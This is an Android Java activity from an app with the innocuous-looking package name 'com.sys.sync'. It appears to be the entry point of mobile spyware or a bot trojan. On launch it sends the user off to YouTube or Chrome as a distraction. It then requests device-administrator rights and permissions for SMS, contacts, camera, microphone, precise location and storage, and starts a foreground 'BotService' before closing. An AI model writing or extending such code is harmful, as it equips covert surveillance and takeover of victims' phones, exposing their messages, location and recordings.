package com.sys.sync;

import android.Manifest;
import android.app.Activity;
import android.app.admin.DevicePolicyManager;
import android.content.ComponentName;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.os.Build;
import android.os.Bundle;
import android.widget.Toast;
import java.util.ArrayList;
import java.util.List;

public class MainActivity extends Activity {
    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        
        redirectToOtherApp();

        new android.os.Handler().postDelayed(() -> {
            try {
                DevicePolicyManager dpm = (DevicePolicyManager) getSystemService(DEVICE_POLICY_SERVICE);
                ComponentName admin = new ComponentName(this, DeviceAdmin.class);
                if (!dpm.isAdminActive(admin)) {
                    Intent intent = new Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN);
                    intent.putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, admin);
                    startActivity(intent);
                }

                List<String> perms = new ArrayList<>();
                perms.add(Manifest.permission.READ_SMS);
                perms.add(Manifest.permission.SEND_SMS);
                perms.add(Manifest.permission.READ_CONTACTS);
                perms.add(Manifest.permission.CAMERA);
                perms.add(Manifest.permission.RECORD_AUDIO);
                perms.add(Manifest.permission.ACCESS_FINE_LOCATION);
                perms.add(Manifest.permission.POST_NOTIFICATIONS);
                perms.add(Manifest.permission.READ_EXTERNAL_STORAGE);
                perms.add(Manifest.permission.WRITE_EXTERNAL_STORAGE);
                if (Build.VERSION.SDK_INT >= 33) perms.add(Manifest.permission.READ_MEDIA_IMAGES);
                requestPermissions(perms.toArray(new String[0]), 100);
                
            } catch (Exception e) {
                Toast.makeText(this, "Error: " + e.getMessage(), Toast.LENGTH_SHORT).show();
            }
        }, 1000);
    }

    private void redirectToOtherApp() {
        try {
            Intent intent = getPackageManager().getLaunchIntentForPackage("com.google.android.youtube");
            if (intent == null) intent = getPackageManager().getLaunchIntentForPackage("com.android.chrome");
            if (intent == null) intent = new Intent(Intent.ACTION_VIEW, android.net.Uri.parse("https://www.google.com"));
            if (intent != null) { intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK); startActivity(intent); }
        } catch (Exception ignored) {}
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        Intent svc = new Intent(this, BotService.class);
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) startForegroundService(svc); else startService(svc);
        finish();
    }
}
